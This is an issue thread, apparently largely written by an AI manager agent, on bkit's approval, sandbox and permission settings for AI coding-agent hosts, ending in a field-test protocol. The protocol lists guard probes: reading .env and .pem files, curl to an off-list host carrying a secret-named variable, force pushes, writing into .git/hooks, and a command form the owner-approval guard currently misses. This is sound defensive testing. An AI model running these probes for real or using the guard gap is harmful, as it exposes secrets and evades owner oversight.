- In manager start checks and worker setup, resolve the actual Git worktree and common Git directory. Check branch, repository identity, ownership and the worker's effective access to its checkout, Git metadata and shared outbox. Check hook protections. Prefer supplying the exact checkout as a worker-specific runtime workspace root where supported. Otherwise show a scoped owner action and recheck from that worker. Support a derived profile with the required effective permissions.
- Test an existing chat with stale `never`, a worker on plain `:workspace`, a valid worker in a repo-local checkout, a hosted checkout outside the roots, and a linked checkout with a stale config. Verify that only the blocked worker pauses. Check the parent directory and unrelated checkouts remain protected. Document removal of temporary profile entries after host-owned cleanup.
- Keep separate evidence for config resolution, the live thread policy, the sandbox write probe and successful message delivery. A passing probe alone does not prove that a dispatch or workflow ran.

## Issue comment — posted 2026-12-18T12:42:37.000Z

## Codex Desktop worker management — scope tool approvals separately from the sandbox

A live manager using `bkit` + `on-request` + `approvals_reviewer = "user"` still prompted for `codex_app.create_thread`. Earlier, `never` had blocked worker messages outright. The manager used the bundled plugin `codex-app-tools@openai-bundled`. An approval for a standalone server such as Serena does not cover this plugin.

### Tested project configuration

For projects that explicitly opt into worker management, add these overrides to the trusted project's `.codex/config.toml` alongside the existing `bkit` profile and `approval_policy = "on-request"`.

```toml
[plugins."codex-app-tools@openai-bundled".mcp_servers.codex_app.tools]
create_thread.approval_mode = "approve"
send_message_to_thread.approval_mode = "approve"
attach_worktree.approval_mode = "approve"
set_thread_archived.approval_mode = "approve"
```

The four tools cover worker creation, dispatch, linking an existing checkout and archiving or restoring a chat. The scope is per tool in the trusted project. It does **not** restrict the destination to this run's worker IDs. Keep explicit owner authorization and target checks in the manager prompt. Leave deletion, sharing, other servers, publishing and all unrelated tools under their existing policies. No server-wide pre-approval.

### Keep three decisions separate

- The sandbox controls filesystem and network access. Full access removes those boundaries, including the sandbox's protection for Git hooks. It does not configure the plugin's per-tool approval modes.
- `on-request` allows required prompts. A user reviewer receives them directly. **Approve for me** uses `approvals_reviewer = "auto_review"` for eligible requests, including eligible MCP calls. Automatic review can decline. Keep the reviewer consumer-owned. The Desktop app server accepted `bkit` + `on-request` + `auto_review` in an ephemeral test without changing the live settings.
- Per-tool `approve` is an explicit exception to the usual review path. It does not supply task authorization or override managed restrictions. See [OpenAI's configuration reference](https://learn.chatgpt.com/docs/config-file/config-reference) and [Auto-review](https://learn.chatgpt.com/docs/sandboxing/auto-review).

### Installer and regression checks

1. Document this as a targeted opt-in. Merge idempotently without adding a duplicate standalone `[mcp_servers.codex_app]` or forcing plugin activation. Preserve explicit consumer restrictions, existing plugin tables, unrelated tools, home settings and reviewer choice. On uninstall remove only bkit-owned entries.
2. Test fresh and existing plugin tables, a stricter consumer override, an absent or disabled plugin, trusted project versus home, and repeated upgrade. Check the effective plugin/server/tool IDs, not just TOML syntax.
3. Both Desktop 0.178.0-alpha.5 and CLI 0.166.0 loaded exactly the four overrides via strict app-server `config/read` in the project, with no server default and no overrides in the home context. The home file was unchanged. Verify prompts and delivery on the next authorized live run. No worker was created, messaged or archived for this test.

Related manager changes belong in [#260 — Feature: Coordinate milestone workstreams with /bkit-manage](https://github.com/cbartens/bkit/issues/260).

## Issue comment — posted 2026-12-18T12:48:21.000Z

## Codex Desktop — verified automatic review with the bkit sandbox

The owner selected **Approve for me** behavior for the managed project. Set these root keys above the first table in the trusted project's `.codex/config.toml` and retain the existing `[permissions.bkit]` definition.

```toml
default_permissions = "bkit"
approval_policy = "on-request"
approvals_reviewer = "auto_review"
```

Keep automatic review an explicit project choice. Document this combination, preserve consumer reviewer choices on upgrade and leave home settings alone. The project setting overrode a home reviewer of `user` in this test. Keep the [four targeted worker tool approvals](https://github.com/cbartens/bkit/issues/1282#issuecomment-7840685205) separate. They remained intact.

`on-request` lets eligible requests reach the reviewer. `auto_review` sends them to automatic review, which can still decline. `never` prevents interactive review. Full access removes the sandbox boundary and is unnecessary for this combination. See [OpenAI’s Auto-review guide](https://learn.chatgpt.com/docs/sandboxing/auto-review).

### Verification and regression cases

- Verified with Desktop’s bundled Codex 0.178.0-alpha.5 and standalone CLI 0.166.0. Both strict app-server config reads and fresh ephemeral project threads, with **no thread overrides**, resolved `bkit`, `on-request`, `auto_review`, workspace writes and network access. Home still resolved `:workspace`, `on-request`, `user`.
- Existing sessions differed. At the first check following the edit, the active manager and two active workers were still on turns started before the change. All three used `on-request` with reviewer `user`. New diagnostic turns in the two idle worker chats retained `on-request/user` and `never/user` respectively. All five showed `bkit`.
- Include cases for fresh threads, existing turns, resumed chats and replacement workers. Compare the **effective** policy, reviewer, profile and workspace access independently. A correct file or profile badge cannot establish the live reviewer. Report stale session settings separately from file drift. Do not interrupt active work or silently change an owner's reviewer.

Related manager checks belong in [#260 — Feature: Coordinate milestone workstreams with /bkit-manage](https://github.com/cbartens/bkit/issues/260).

## Issue comment — posted 2026-12-18T12:50:41.000Z

## Owner approval of the sensitive-file changes

The owner approved the sensitive-file changes in this plan as the issue body stands now. He answered "Yes, on-request (Recommended)" on a question card in the manager chat of [#1094 — Manage: v6.4 milestone](https://github.com/cbartens/bkit/issues/1094) on 18 December 2026. This matches his own [decision to use `on-request` for Codex](https://github.com/cbartens/bkit/issues/1282#issuecomment-7839610694).

**Correction:** the manager's first wording of the question wrongly said `approval_policy = "never"`. The owner approved `on-request`, not `never`.

### What the approval covers

These are the host settings bkit installs into consumer repos so that managed runs go smoothly.

- **Codex, new project file `.codex/config.toml`:** root keys `default_permissions = "bkit"` and `approval_policy = "on-request"` above the first table, plus `[permissions.bkit]` (`extends = ":workspace"`, `network.enabled = true`) and `[permissions.bkit.filesystem.":workspace_roots"]` (`".git" = "write"`, `".git/hooks" = "read"`). Consumer root keys and `[mcp_servers.*]` tables survive install, upgrade and uninstall.
  - `.bkit/core/engine/install/codex-config.ts` (new): merges and strips those entries (Task 1).
  - `.bkit/core/engine/install/modules/codex.ts` and `.bkit/core/engine/commands/install/upgrade.ts`: write the file on install and upgrade (Task 2).
  - `.bkit/core/engine/install/manifest.ts` (`CODEX_MANIFEST`) and `.bkit/core/engine/commands/install/uninstall.ts`: register the file, and on uninstall remove only bkit's entries (Task 2).
  - `bkit check` reports drift when a managed entry is missing or changed, including a managed `approval_policy = "never"`.
- **Cursor, `.cursor/cli.json`:** `writeCursorCliPermissionsArtifact` in `.bkit/core/engine/install/cloud-env.ts` pre-approves `Mcp(github:*)`, `Mcp(linear:*)` and `Mcp(jira:*)`, without duplicating servers the consumer already lists (Task 3).
- **OpenCode, `.bkit/shared/.opencode/opencode.json`:** adds `"github_*"`, `"linear_*"` and `"jira_*"` as `"allow"` under `permission` (Task 3).

The tests, the `providers.md` update and the decision row in Tasks 1-4 go with these changes.

### What it does not cover

- The opt-in per-tool `approval_mode = "approve"` entries for `codex-app-tools@openai-bundled` in the [worker management comment](https://github.com/cbartens/bkit/issues/1282#issuecomment-7840685205). They are not in the plan body yet, so they need their own approval once added.
- Any home file such as `~/.codex/config.toml`. The plan keeps those out of scope.

The body has no `Sensitive-file changes` entry and no open question marked pending, so it is unchanged. This comment is the record of the approval.

## Issue comment — posted 2026-12-18T13:07:53.000Z

## Plan revision: Codex field-report changes folded in

The owner asked for this in the manager chat of [#1094 — Manage: v6.4 milestone](https://github.com/cbartens/bkit/issues/1094) on 18 December 2026, relayed via the #1094 manager: "note 1282 field comments re required codex changes, all recently tested in codex". The plan body above now carries the installer-side changes those comments name. No task was renumbered, removed or reordered.

### What changed

- **Merger keeps consumer approval settings (Task 1, Success Criteria, Edge Cases, test matrix).** `approvals_reviewer` and any `[plugins."codex-app-tools@openai-bundled".mcp_servers.codex_app.tools]` table survive install, upgrade and uninstall word for word, including stricter consumer values. bkit never adds `[mcp_servers.codex_app]`, and its own entries carry no absolute path or `workspace_roots` grant. Sources: [worker tool approvals](https://github.com/cbartens/bkit/issues/1282#issuecomment-7840685205), [automatic review](https://github.com/cbartens/bkit/issues/1282#issuecomment-7840818075), [existing chats and linked checkouts](https://github.com/cbartens/bkit/issues/1282#issuecomment-7840233713).
- **`bkit check` home advisories match the shipped project file (Task 2, Success Criteria, Edge Cases, test matrix).** The field report found that a home `default_permissions = "bkit"` with no `[permissions]` table in the home file breaks Desktop **Custom (config.toml)**, while a check run from the repo still passes. `bkit check` gains a read-only advisory that names the home file in that case. Fixtures cover the legacy override, a missing home table, an undefined profile, a valid project-only setup and the layered recovery. Source: [field report](https://github.com/cbartens/bkit/issues/1282#issuecomment-7839545026).
- **Existing advisories that contradict the owner's decisions (Task 2).** Two changes follow from the decisions rather than being named outright:
  - The home `approval-policy` advisory in `.bkit/core/engine/checks/after/host-permissions.ts` tells users to set `approval_policy = "never"`, the value that made Codex refuse worker dispatches. It is removed, because the project file now pins `on-request` and `bkit check` drift covers it.
  - The `sandbox-mode` / `sandbox-override` actions tell users to put network and Git exceptions in the home file. They now point at the project file instead.
  - The reviewer advisory names the project file and stays quiet when the project sets a reviewer.
  - Sources: [on-request decision](https://github.com/cbartens/bkit/issues/1282#issuecomment-7839610694), [field report](https://github.com/cbartens/bkit/issues/1282#issuecomment-7839545026), [automatic review](https://github.com/cbartens/bkit/issues/1282#issuecomment-7840818075).
- **Home files stay untouched on all five hosts (Task 3, Success Criteria, test matrix).** The five-host test seeds a user-level config for each host and checks that it stays byte-identical through install, upgrade, check and uninstall. Source: [field report](https://github.com/cbartens/bkit/issues/1282#issuecomment-7839545026).
- **providers.md Codex row (Task 4, Success Criteria).**
  - `approval_policy` changes from `"never"`/`"on-failure"` to `"on-request"`.
  - `approvals_reviewer = "auto_review"` is documented as the tested explicit project choice behind **Approve for me**.
  - The four `codex_app` per-tool approvals are documented as a consumer opt-in.
  - Sources: [on-request decision](https://github.com/cbartens/bkit/issues/1282#issuecomment-7839610694), [worker tool approvals](https://github.com/cbartens/bkit/issues/1282#issuecomment-7840685205), [automatic review](https://github.com/cbartens/bkit/issues/1282#issuecomment-7840818075).
- **Checks with the real Codex binary at dogfood time (Task 4, Edge Cases, settled defaults).** These run by hand in a Codex-trusted checkout:
  - `codex app-server --print-startup-config` from the checkout and from home;
  - `codex sandbox` write probes with the project default and `-P bkit`.
  - If the binary or a trusted checkout is missing, the check is recorded as not run. They stay out of the test suite because CI has no Codex binary. Source: [field report](https://github.com/cbartens/bkit/issues/1282#issuecomment-7839545026).
- **Settled defaults, Out of Scope, Smallest fix, Breaking Changes, References** updated to match.

What the comments verified live: the project profile, the sandbox probes and the home-selector failure on Codex CLI 0.166.0. The reviewer and per-tool approvals were confirmed by configuration reads on Desktop's bundled Codex 0.178.0-alpha.5 and CLI 0.166.0. Live prompts and message delivery with the per-tool approvals were not tested, by the comment's own account.

### Needs your attention: worker tool approvals

The four `codex_app` entries (`create_thread`, `send_message_to_thread`, `attach_worktree`, `set_thread_archived`) let the manager create chats, message them, link a checkout and archive chats with no review. They apply in every chat of the project, not just this run's workers. That loosens approval for actions outside the bkit sandbox, and `attach_worktree` can widen what a chat can reach. The plan therefore **documents them as a consumer opt-in and never writes them**. If you want bkit to write them, that needs a new opt-in switch that nobody has designed yet, plus its own sensitive-file approval.

### Dropped

- **Manager and worker checks of live thread settings, worker access to linked checkouts, worktree path choice, owner authorization for worker tools.** These are manager behaviour, not installer settings. The comments themselves place them in [#260 — Feature: Coordinate milestone workstreams with /bkit-manage](https://github.com/cbartens/bkit/issues/260). They are listed under Out of Scope.
- **Home recovery examples (`default_permissions = ":workspace"`, home `workspace_roots` grant for a linked checkout).** These are home-file edits. The plan keeps home files untouched, so the advisory points the owner at them instead.
- **Switching an existing chat through Ask for approval and back to bkit.** The comment calls this a troubleshooting tip, not a requirement, and it is about live session state, so it belongs to #260's checks.
- **Automated Codex-binary tests in the suite.** CI has no Codex binary, and `docs/testing.md` forbids a test that skips when a tool is missing. They run by hand at dogfood time instead (above).
- **Writing `approvals_reviewer = "auto_review"` by default.** The project layer overrides home, so writing it would silently replace a home `"user"` reviewer. The comment asks to keep it an explicit project choice.

Already in the plan and unchanged: the `on-request` decision, `never` flagged as drift, and a linked checkout that still holds `never` (the same drift edge case covers it).

### Sensitive-file changes pending your approval

Your 12:50Z approval covered the body as it stood then. These additions are marked **PENDING** in the new `Sensitive-file changes` section:

- `.bkit/core/engine/checks/after/host-permissions.ts`: the new home-selector advisory, shorter sandbox advisories, removal of the `approval-policy` advisory, and the reviewer advisory going quiet when the project sets one.
- `.bkit/core/engine/install/codex-config.ts`: keeps consumer `approvals_reviewer` and `[plugins.*]` tables verbatim, never writes the `codex_app` entries or `[mcp_servers.codex_app]`, and writes no absolute path or `workspace_roots` grant.

Please review the revised plan body above and approve or change the two pending items and the worker-tool approach.

## Issue comment — posted 2026-12-18T13:12:57.000Z

## Field report · Codex Desktop manager and resumed worker used different reviewers

On 18 December 2026 a fresh manager resumed an existing local sidebar worker in the same project. The message arrived and the worker completed a read-only preflight. **The manager used automatic review, but the worker still routed approval requests to the user.**

<!-- prettier-ignore -->
| Setting | Project config | Manager | Resumed worker |
| --- | --- | --- | --- |
| Permission profile | `bkit` | Workspace write with shared Git access | `bkit`, workspace write with shared Git access |
| Approval policy | `on-request` | `on-request` | `on-request` |
| Approval reviewer | `auto_review` | `auto_review` | `user` |

The worker reported the reviewer from its **new turn** after the project config change. It confirmed network access, a writable checkout, shared Git directory and outbox, and read-only hooks. The manager stopped before dispatching the full wave. The evidence establishes the mismatch. Whether it comes from saved chat settings or another host override remains open.

**Suggested acceptance check for the Codex installer and upgrade path**

1. Start a worker with manual review, then configure automatic review in the trusted project and open a fresh manager.
2. Compare a new worker with the resumed worker. Read the effective profile, policy and reviewer independently in each current turn. A successful message or writable checkout cannot establish reviewer parity.
3. If the reviewer differs, name the affected chat and both values before dispatch. Show how to align the chat or retain manual review by choice. Preserve intentional user settings and all owner-only approvals.

Related [manager preflight field report](https://github.com/cbartens/bkit/issues/260#issuecomment-7841341599).

## Issue comment — posted 2026-12-18T13:13:22.000Z

## Plan revision: owner answers on the revision and the worker tool approvals

The owner answered two questions in the manager chat of [#1094 — Manage: v6.4 milestone](https://github.com/cbartens/bkit/issues/1094) on 18 December 2026, relayed via the #1094 manager:

1. Asked whether to accept [the revision in comment 7841274390](https://github.com/cbartens/bkit/issues/1282#issuecomment-7841274390) and approve the new sensitive files `host-permissions.ts` and `codex-config.ts`, the owner answered: "keep 1282 on hold do something other issue". So the revision is **not accepted**, those two files are **not approved**, and this issue is **on hold**.
2. Asked who adds the four `codex_app` tool approvals that the Codex Desktop manager needs to create, message, link and archive chats, the owner answered: "bkit writes them". So `bkit install` and `bkit upgrade` write them into the project `.codex/config.toml`.

### What changed in the plan body

- **Top of the plan:** a new line says the issue is on hold and that revision 7841274390 and its sensitive files are not yet accepted.
- **Success Criteria:** the merger criterion now says bkit writes its four `codex_app` per-tool approvals and keeps every other `[plugins.*]` entry and stricter consumer values verbatim. The `providers.md` criterion now says install and upgrade write them, not that they are a consumer opt-in.
- **Edge Cases:** the `codex_app` row now says the merger adds each missing entry of the four once, keeps stricter consumer values and unrelated tools, and uninstall removes only bkit-owned entries.
- **Derived Test Matrix:** new unit row in `.bkit/core/engine/install/codex-config.test.ts` for writing the four entries once, keeping a stricter consumer value, no server-wide approval, and stripping only bkit's entries.
- **Task 1:** `codex-config.ts` now also manages the four entries (`create_thread`, `send_message_to_thread`, `attach_worktree`, `set_thread_archived`, each `approval_mode = "approve"`, per tool, never server-wide), with a new TEST FIRST `writes the four codex_app tool approvals once, keeps a stricter consumer value, and strips only bkit entries`. The tool names come from [the worker tool approvals comment](https://github.com/cbartens/bkit/issues/1282#issuecomment-7840685205).
- **Task 4:** the `providers.md` Codex bullet now documents that install and upgrade write the four entries, instead of a consumer opt-in snippet.
- **Settled defaults:** the "consumer opt-in that bkit never writes" default is replaced by the owner's answer.
- **Sensitive-file changes:** the existing `codex-config.ts` item no longer says bkit never writes the `codex_app` entries, and a new **PENDING** item covers the four entries in the project `.codex/config.toml`. The owner chose the route; the exact change still needs his approval.

No task was renumbered, removed or reordered.

### Status

This issue is **on hold**. Nothing in it is approved for build yet: not revision 7841274390, not the two pending sensitive files, and not the new `codex_app` entries.

## Issue comment — posted 2026-12-18T13:25:36.000Z

## Field-test protocol: measure the best host settings before the build

### Status

[#1282 — Ship aligned smooth-run host settings across all five hosts](https://github.com/cbartens/bkit/issues/1282) is **not buildable yet**. The build waits until the field tests below have run on every host and surface, and the plan has been revised to the settings they measure.

The owner said so on 18 December 2026 in the manager chat of [#1094 — Manage: v6.4 milestone](https://github.com/cbartens/bkit/issues/1094), relayed via the #1094 manager:

> "Re 1282 we cannot build yet we need to do some field tests in all hosts cli and desktop first to test the actual best working settings and configs - document that and what it should look like in new comment - should include trying all different permission levels and tools bkit might need across manager and workers and so on"

**Why a correct config file is not enough.** The Codex field reports on this issue (11:51Z, 12:22Z, 12:42Z, 12:48Z and 13:12Z) found three failures that a config check alone missed:

- `approval_policy = "never"` made Codex refuse two worker dispatches, so the messages never arrived.
- Existing chats kept their old approval policy after the file changed.
- A resumed worker used a different reviewer from its manager.

The other four hosts have not been measured this way, and Codex has not been measured beyond those reports.

### 1. Test setup (the same on every host)

- **Scratch consumer.** Install bkit from a packed tarball into a fresh folder, not into this repo: `bkit install --claude --codex --antigravity --cursor --opencode=openrouter --tracker=github`.
- **Local remote.** Make a local bare repo the scratch consumer's `origin`, so that push probes (`main` and force pushes included) never reach GitHub.
- **Tracker test issue.** The owner names one test issue for tracker write probes. Every other tracker call only reads.
- **Trust.** Trust the project on each host, so that project hooks and rules load. This means the Claude trust dialog and Codex project trust.
- **Home-file watch.** Before and after each host's sessions, hash every user-level config file with `shasum`, and record only whether the hash changed and which key changed, never the values:
  - `~/.claude/settings.json`
  - `~/.codex/config.toml`
  - `~/.cursor/cli-config.json`
  - `~/.config/opencode/opencode.jsonc`
  - `~/.gemini/config/config.json`
- **Effective settings.** In every session, read the settings that are actually in force from inside the chat, for example `get_session` on Claude desktop or a diagnostic turn on Codex. Record them next to the picker label or file value, never instead of it.
- **Owner at the keyboard.** These cells need the owner present: desktop pickers, Allow taps, Remote Control from the phone, and Claude desktop `start_session`, which works only on a turn the owner typed.
- **Scope.** The probes test honest mistakes and normal work, not deliberate attempts to get around a guard (goal "Agents mean well").

### 2. Hosts and surfaces

"Verify" means the surface's existence or behaviour is not confirmed: confirm it first, and record "not available" if it does not exist.

<!-- prettier-ignore -->
| Host | Surface | Exists? (source) | Version on the test machine, 18 Dec 2026 |
| --- | --- | --- | --- |
| Claude | Claude Code CLI (`claude`) | Yes (`providers.md` § Guardrails, live checks) | 2.1.317 |
| Claude | Claude desktop app, Code chats | Yes (`providers.md` § Smooth managed runs) | record it |
| Codex | Codex CLI (`codex`) | Yes (`providers.md`, field reports) | codex-cli 0.166.0 |
| Codex | Codex desktop app | Yes (field reports on this issue) | bundled Codex 0.178.0-alpha.5 in the 12:22Z report; record it again |
| Cursor | Cursor IDE agent | Yes (`providers.md` § Supported hosts) | record it |
| Cursor | Cursor CLI (`cursor-agent` / `agent`) | **Verify.** On the test machine both names point to an agent host that Cursor installed (`~/.cursor/agent-host-install.json`). Its `--version` prints `grok 2.0.21 (…) [unified]`, and its flags differ from the `cursor-agent` that `providers.md` describes. Confirm that it is Cursor's current CLI and that it still reads `.cursor/cli.json`. | as printed |
| OpenCode | OpenCode CLI / TUI (`opencode`) | Yes (`providers.md` § Guardrails, live checks) | v2.1.4 |
| OpenCode | OpenCode desktop app (`OpenCode.app`) | **Verify.** It is installed, and `providers.md` § macOS GUI-isolation launches it. Nothing records whether it shares permissions, plugins and sessions with the CLI. | record it |
| OpenCode | OpenCode web (`opencode serve`) | **Verify.** `opencode --help` lists "Start the v2 API and web server". Test it only if it turns out to be a separate agent surface. | v2.1.4 |
| Antigravity | Antigravity app 2.0 (`Antigravity.app`) | Yes (`providers.md`) | record it |
| Antigravity | Antigravity IDE (`Antigravity IDE.app`) | Installed. `providers.md` § Per-surface compaction behaviour marks pre-2.0 builds as unverified. | record it |
| Antigravity | Antigravity CLI (`agy`) | Yes (`providers.md`; the live check used 1.5.19) | 1.6.0 |

### 3. Roles

<!-- prettier-ignore -->
| Role | What it is | How to start it |
| --- | --- | --- |
| Plain chat | A direct chat with no workflow | Open a chat in the scratch consumer |
| Orchestrator | A `/bkit-*` workflow run | Run a workflow on the tracker test issue until it has started one subagent and passed one gate. Start it with `/bkit-<phase>`, with `$bkit-<phase>` on Codex, or with the plugin skill on Antigravity. |
| Subagent | A subagent that the orchestrator starts | The host's own tool: Claude `Agent`, Codex `spawn_agent` (`fork_turns: "none"`), Cursor `Task`, OpenCode subagent, Antigravity `invoke_subagent` / `swarm` |
| Manager | The `/bkit-manage` manager. Today this is the manager prompt of [#260 — Feature: Coordinate milestone workstreams with /bkit-manage](https://github.com/cbartens/bkit/issues/260). | Follow that prompt's column for the host |
| Managed worker | A chat that the manager starts. It is covered by the run's `active` marker, so the guard treats it as a managed run. | Claude `start_session`, Codex `create_thread`, Antigravity `swarm(action="add")`. **Cursor and OpenCode: verify** whether a route exists at all; `providers.md` marks managed orchestration as unverified on both. |

### 4. Permission levels per host, strictest first

Test every level listed. A level that breaks the run in the plain-chat role is still tried in every other role it can run in, but only up to the first operation that blocks; record that operation and move on.

#### Claude (CLI and desktop)

<!-- prettier-ignore -->
| Level | Where it is set |
| --- | --- |
| `plan` | CLI `--permission-mode plan`. On desktop, the chat's `+` menu, then **Permission mode**. In files, `permissions.defaultMode` in `.claude/settings.json`, `.claude/settings.local.json` or `~/.claude/settings.json`. |
| `manual` | Same places. CLI 2.1.317 lists `manual`, but bkit's check reads `"default"` from `defaultMode` (`.bkit/core/engine/checks/after/host-permissions.ts:292`). **Verify** which name the settings files accept. |
| `dontAsk` | Same places. CLI 2.1.317 lists it; `providers.md` does not mention it yet. |
| `acceptEdits` | Same places. bkit ships `defaultMode: acceptEdits`. |
| `auto` | Same places. Known so far: it drops `Bash(*)`, and its safety check refused `--by=owner` and `set_remote_control`. |
| `bypassPermissions` | Desktop: turn on **Allow bypass permissions mode** in Settings > Code, then pick it in the `+` menu. CLI: `--permission-mode bypassPermissions`. This is the current manager pick, live-verified on desktop only. |

Vary inside each level:

- `permissions.allow`, `ask` and `deny` rows in the project file, the `.local` file and the home file;
- the `--by=owner` ask rows from [#1234 — Let the owner answer from any chat through the host's Allow prompt](https://github.com/cbartens/bkit/issues/1234);
- a trusted against an untrusted workspace.

#### Codex (CLI and desktop)

<!-- prettier-ignore -->
| # | Sandbox or permission profile | `approval_policy` | `approvals_reviewer` | Desktop picker / CLI |
| --- | --- | --- | --- | --- |
| X1 | `read-only` | `on-request` | `user` | CLI `-s read-only -a on-request` |
| X2 | built-in `:workspace` | `on-request` | `user` | **Ask for approval** |
| X3 | `bkit` profile | `on-request` | `user` | **Custom (config.toml)** |
| X4 | `bkit` profile | `on-request` | `auto_review` | **Custom (config.toml)** |
| X5 | `workspace-write` | `on-request` | automatic review | **Approve for me**; CLI `--approve-for-me` |
| X6 | `bkit` profile | `never` | n/a | **Custom (config.toml)**. Re-run only the dispatch probe on the newer desktop build: the 11:54Z decision already recorded the refusal. |
| X7 | `danger-full-access` | `never` | n/a | **Full access**; CLI `--dangerously-bypass-approvals-and-sandbox` |

- **Where the settings live:**
  - root keys and `[permissions.bkit]` in the project `.codex/config.toml`, which loads only once the project is trusted;
  - `~/.codex/config.toml`;
  - `~/.codex/<name>.config.toml`, selected with `-p <name>`;
  - CLI `-a`, `-s` and `-c key=value`;
  - `.codex/rules/bkit.rules` `prefix_rule` decisions.
- **Vary in X3 and X4:**
  - the four `codex_app` per-tool approvals, on and off;
  - `default_tools_approval_mode = "approve"` on the tracker MCP server;
  - a fresh chat, an existing chat and a resumed chat.
- **Verify:** `untrusted` and `on-failure`. `providers.md` and [#1279 — Check ideal host settings at manage start via bkit tips](https://github.com/cbartens/bkit/issues/1279) name them, but `codex --help` 0.166.0 offers only `on-request` and `never`.

#### Cursor (IDE and CLI)

<!-- prettier-ignore -->
| Level | Where it is set |
| --- | --- |
| IDE: each auto-run option the agent settings offer, strictest first | Cursor Settings, agent section; **verify** the exact option names and record them as shown. The MCP auto-run list is user-level only (`providers.md`). |
| CLI: `--permission-mode` `plan`, `default`, `dontAsk`, `acceptEdits`, `auto`, `bypassPermissions` | As the binary on PATH reports them; **verify** their meaning once the binary is confirmed as Cursor's. |
| CLI: `--always-approve` | Flag ("Auto-approve all tool executions") |
| CLI: `--sandbox enabled`, `disabled` or a profile | Flag, or `sandbox.mode` and `sandbox.networkAccess` in `~/.cursor/cli-config.json` |
| CLI: `approvalMode` | `~/.cursor/cli-config.json`. `allowlist` is set on the test machine; **verify** the other values. |

The project files `.cursor/cli.json` (`permissions.allow` / `deny`, generated by bkit) and `.cursor/hooks.json` stay as installed.

#### OpenCode (CLI, desktop app, web)

<!-- prettier-ignore -->
| Level | Where it is set |
| --- | --- |
| Every tool `"ask"` | `permission` in `.opencode/opencode.json` (project) or `~/.config/opencode/opencode.jsonc` (home) |
| bkit as shipped: `"*": "allow"` plus `permission.bash` deny rows, the `read` map and `webfetch: "allow"` | `.opencode/opencode.json` |
| As shipped, plus `--auto` ("Auto-approve permissions that are not explicitly denied") | Run flag |
| Plus `permission.external_directory` allowed, for worktrees outside the repo | Project or home file |

Vary: `--standalone` against the background service. The service keeps the environment it started with (`providers.md` § macOS GUI-isolation).

#### Antigravity (app, IDE, CLI)

<!-- prettier-ignore -->
| Level | Where it is set |
| --- | --- |
| CLI `--mode plan` | Flag |
| CLI `--mode accept-edits` | Flag |
| CLI `--mode auto` | Flag |
| Each of the above with `--sandbox` | Flag |
| CLI `--dangerously-skip-permissions` | Flag |
| App and IDE: each permission preset the picker offers, strictest first, ending with Turbo | `~/.gemini/config/config.json` `userSettings.permissionPreset` (`AGENT_PERMISSION_PRESET_TURBO` on the test machine). **Verify** the other presets' exact names; `providers.md` gives only words (ask, review, manual, strict, secure, Turbo / Eager). |

Vary:

- these `userSettings` keys: `autoExecutionPolicy`, `artifactReviewMode`, `browserJsExecutionPolicy`, `globalPermissionGrants` (MCP grants) and `remoteControlEnabled`;
- the app toggles **Run-in-background**, **Internet Access** and **Non-Workspace File Access**.

Antigravity has no project-level permission file (`providers.md` § Permissions / auto-approve), so every Antigravity level is a home or app setting.

### 5. Operations to run in each role and level

The expected result follows each probe. "Refused once" means the guard refuses the first call and lets the identical retry run.

**Files and Git**

- [ ] Edit a source file in the repo. Expected: the first edit shows the GateGuard checklist.
- [ ] Write a file under the repo-root `tmp/`. Expected: no checklist.
- [ ] Write a file in a sibling folder outside the repo.
- [ ] Write in `.git` with `git worktree add`, then run `touch .git/hooks/probe`. Expected: the hooks write is denied where a sandbox protects hooks.
- [ ] Create a worktree with `bkit worktrees setup`, then run `git worktree remove` on it while it is clean.
- [ ] `git commit` on a feature branch.
- [ ] `git push` of a feature branch to the local `origin`. Expected: refused once.
- [ ] `git push origin main`. Expected: an ask in a direct Claude or Cursor chat; a hard deny in a workflow, in a managed run, and on Codex, OpenCode and Antigravity.
- [ ] `git push --force` and `git commit --no-verify`. Expected: hard deny.

**Network**

- [ ] `curl -sI` a host on `.bkit/allowlist.json`, then a host off it. Expected: the off-list call is refused once.
- [ ] The host's own fetch tool (`WebFetch`, `webfetch`, `read_url`) on the same two hosts.
- [ ] `curl` an off-list host with a dummy secret-named variable (`PROBE_TOKEN=dummy`). Expected: hard deny.

**GitHub and tracker**

- [ ] `gh issue view <test issue> --json title` and one `gh api` read.
- [ ] Tracker MCP: read the test issue, then post one comment on it.
- [ ] `gh pr merge` on a PR number that does not exist. Expected: the production tier decides before GitHub answers.

**bkit CLI**

- [ ] `bkit status`, `bkit check`, and `bkit ledgers query --ledger=knowledge --status=ACTIVE --brief`.
- [ ] `bkit decisions apply --by=owner` with no pending decision. Expected: an Allow prompt on a host that can prompt, a deny elsewhere ([#1234 — Let the owner answer from any chat through the host's Allow prompt](https://github.com/cbartens/bkit/issues/1234)); the CLI then exits 2 on the no-op path.
- [ ] `"$B" decisions apply --by=owner`, with `B` holding the bkit path. Expected: the same verdict once #1234 lands; the guard misses this form today.
- [ ] `bkit manage end`. Expected: hard deny.

**Guards and hooks**

- [ ] The rules-read advisory appears at session start.
- [ ] Hard deny: `git stash drop stash@{99999}`, and `printf '' >> .claude/settings.json`, which changes nothing even if it runs.
- [ ] Refused once, then retried: `git switch -c probe` in the main checkout.
- [ ] Secret reads: `cat .env` and the read tool on `.env` (refused once each); the read tool on `probe.pem` (denied).
- [ ] Shell-as-edit advisory: `sed -i` on a source file.
- [ ] ReadGuard note on a repeat read of an unchanged range.
- [ ] Every refused-once retry appears in `<git-common-dir>/bkit-outbox/guard/retries.jsonl`, and during a managed run in the run's `inbox.jsonl`.

**Subagents**

- [ ] Start one subagent with the host's own tool. Check that its model and effort match its pin.
- [ ] Repeat one hard-deny probe and one refused-once probe from inside the subagent.

**Manager and workers**

- [ ] Start a worker. Read its effective mode, model and effort, and compare them with the manager's.
- [ ] Message the worker, read the worker's chat, and confirm the message arrived.
- [ ] Archive the worker, and restore it where the host allows.
- [ ] Turn Remote Control on and off: Claude `set_remote_control`, Antigravity `remoteControlEnabled`; on the other hosts, verify whether it exists.
- [ ] Send an owner notification (Claude `PushNotification`; verify on the others) and read the usage meter.
- [ ] **Owner answer through the Allow prompt:**
  - The owner types an answer in the manager chat, the manager runs `--by=owner`, and the owner taps Allow.
  - Repeat with the owner's words relayed to a worker.
  - Repeat from the phone through Remote Control.
- [ ] Codex only: a worker whose checkout lies outside the main repo (`~/.codex/worktrees/<id>/<repo>`). Check that it can write its checkout, the shared Git directory and `<git-common>/bkit-outbox`.

**Long runs**

- [ ] A 15-minute foreground command (`sleep 900`). Note where the host stops or moves it.
- [ ] The same command in the background. Note whether the agent is told when it ends.
